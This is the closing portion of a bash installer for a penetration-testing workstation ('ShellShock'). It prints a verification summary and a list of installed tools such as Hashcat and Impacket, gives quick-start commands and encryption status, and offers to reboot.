    chown "$USERNAME":"$USERNAME" "$USER_HOME/CLAUDE.md"
    log_info "Default CLAUDE.md created at $USER_HOME/CLAUDE.md"
fi

# ============================================
# PHASE 17: COMPLETION
# ============================================
log_section "Phase 17: Installation Complete"

echo ""
log_info "Quick verification summary..."

# Check Bash Default Shell Status
if [[ "$(getent passwd "$USERNAME" | cut -d: -f7)" == "/bin/bash" ]]; then
    echo -e "${GREEN}✓${NC} Bash Default Shell: Set"
else
    echo -e "${YELLOW}⚠${NC} Bash shell configuration will apply after login"
fi

GO_TOOL_COUNT=$(ls "$USER_HOME/go/bin" 2>/dev/null | wc -l)
echo -e "${GREEN}✓${NC} Go tools: $GO_TOOL_COUNT installed"

REPO_COUNT=$(ls -d "$USER_HOME/tools/repos"/*/ 2>/dev/null | wc -l)
echo -e "${GREEN}✓${NC} Repositories: $REPO_COUNT cloned"

WIN_BIN_COUNT=$(ls "$USER_HOME/tools/windows"/*.exe 2>/dev/null | wc -l)
echo -e "${GREEN}✓${NC} Windows binaries: $WIN_BIN_COUNT files"

clear
echo -e "${GREEN}"
cat << 'EOF_FINAL'
╔═══════════════════════════════════════════════════════════════╗
║         SHELLSHOCK — INSTALLATION COMPLETE               ║
╚═══════════════════════════════════════════════════════════════╝
EOF_FINAL
echo -e "${NC}\n"

echo -e "${YELLOW}Account:${NC} ${GREEN}$USERNAME${NC} | ${YELLOW}Password:${NC} ${GREEN}$USERNAME${NC}"
echo ""
echo -e "${CYAN}✓ Installed:${NC}"
echo -e "  • Go $(/usr/local/go/bin/go env GOVERSION 2>/dev/null) + security tools"
echo -e "  • Bash shell with HTB Pwnbox color scheme"
echo -e "  • John the Ripper + Hashcat"
[[ "$IS_VIRTUALBOX" == "true" ]] && echo -e "  • VirtualBox Guest Additions"
echo -e "  • Impacket + QoL shortcuts"
echo -e "  • HTB workflow automation"
if [[ "$FDE_ACTIVE" == "true" ]]; then
    echo -e "  • Encrypted-at-rest engagements (whole-disk LUKS detected)"
elif [[ "$VAULT_OK" == "true" ]]; then
    echo -e "  • Encrypted-at-rest engagements vault (gocryptfs fallback — no whole-disk encryption detected)"
else
    echo -e "  ${RED}• ~/engagements is NOT encrypted — vault setup failed. Run: gocryptfs -init ~/.engagements.cipher${NC}"
fi
echo -e "  • 70+ pentesting tools"
echo ""
echo -e "${CYAN}📖 Documentation & Scripts:${NC}"
echo -e "  ${GREEN}~/Desktop/SHELLSHOCK-DOCS/${NC}"
echo -e "  ${GREEN}~/Desktop/ShellShock-Scripts/${NC} - Supplemental utilities"
echo ""
echo -e "${YELLOW}💡 Quick Start:${NC}"
if [[ "$FDE_ACTIVE" != "true" ]]; then
    echo -e "  ${GREEN}unlock-engagements${NC}    # Unlock the encrypted engagements vault (do this first)"
fi
echo -e "  ${GREEN}htb-new${NC} machine       # Create HTB engagement"
echo -e "  ${GREEN}secretsdump${NC}           # No more 'impacket-' prefix!"
echo -e "  ${GREEN}serve${NC}                 # Quick HTTP server"
echo ""
echo -e "${YELLOW}⚠  Post-Install Setup:${NC}"
echo -e "  ${GREEN}~/.config/htb-terminal-setup.sh${NC}   # Apply HTB Pwnbox terminal colors"
echo -e "  ${GREEN}shellshock-darkmode.sh${NC} from ShellShock-Scripts (system dark mode)"
echo ""
if [[ "$FDE_ACTIVE" != "true" ]]; then
    echo -e "${YELLOW}⚠  No whole-disk encryption detected:${NC} only ~/engagements is encrypted (gocryptfs fallback)."
    echo -e "   For real transparent whole-disk encryption, reinstall using ${GREEN}autoinstall/preseed-luks.cfg${NC} (see README)."
    echo ""
fi

# Special message if 'user' account was disabled
if id "user" &>/dev/null && [[ "$USERNAME" != "user" ]]; then
    if ! passwd -S user 2>/dev/null | grep -q "P"; then
        echo -e "${RED}⚠  Important:${NC} Default 'user' account disabled"
        echo -e "   Log in as: ${GREEN}$USERNAME${NC}"
        echo ""
    fi
fi

echo -e "${RED}⚠  Reboot required${NC} for all changes (VBox Guest Additions, shell config, etc.)"
echo ""

read -p "Reboot now? (y/n): " -n 1 -r
echo ""
if [[ $REPLY =~ ^[Yy]$ ]]; then
    echo -e "\n${YELLOW}Rebooting in 5 seconds...${NC}"
    sleep 5
    reboot
else
    echo -e "\n${YELLOW}Remember to:${NC}"
    echo -e "  1. ${GREEN}sudo reboot${NC}"
    echo -e "  2. Log in as ${GREEN}$USERNAME${NC} (password: ${GREEN}$USERNAME${NC})"
    echo -e "\n${CYAN}Happy hunting! 🎯${NC}\n"
fi
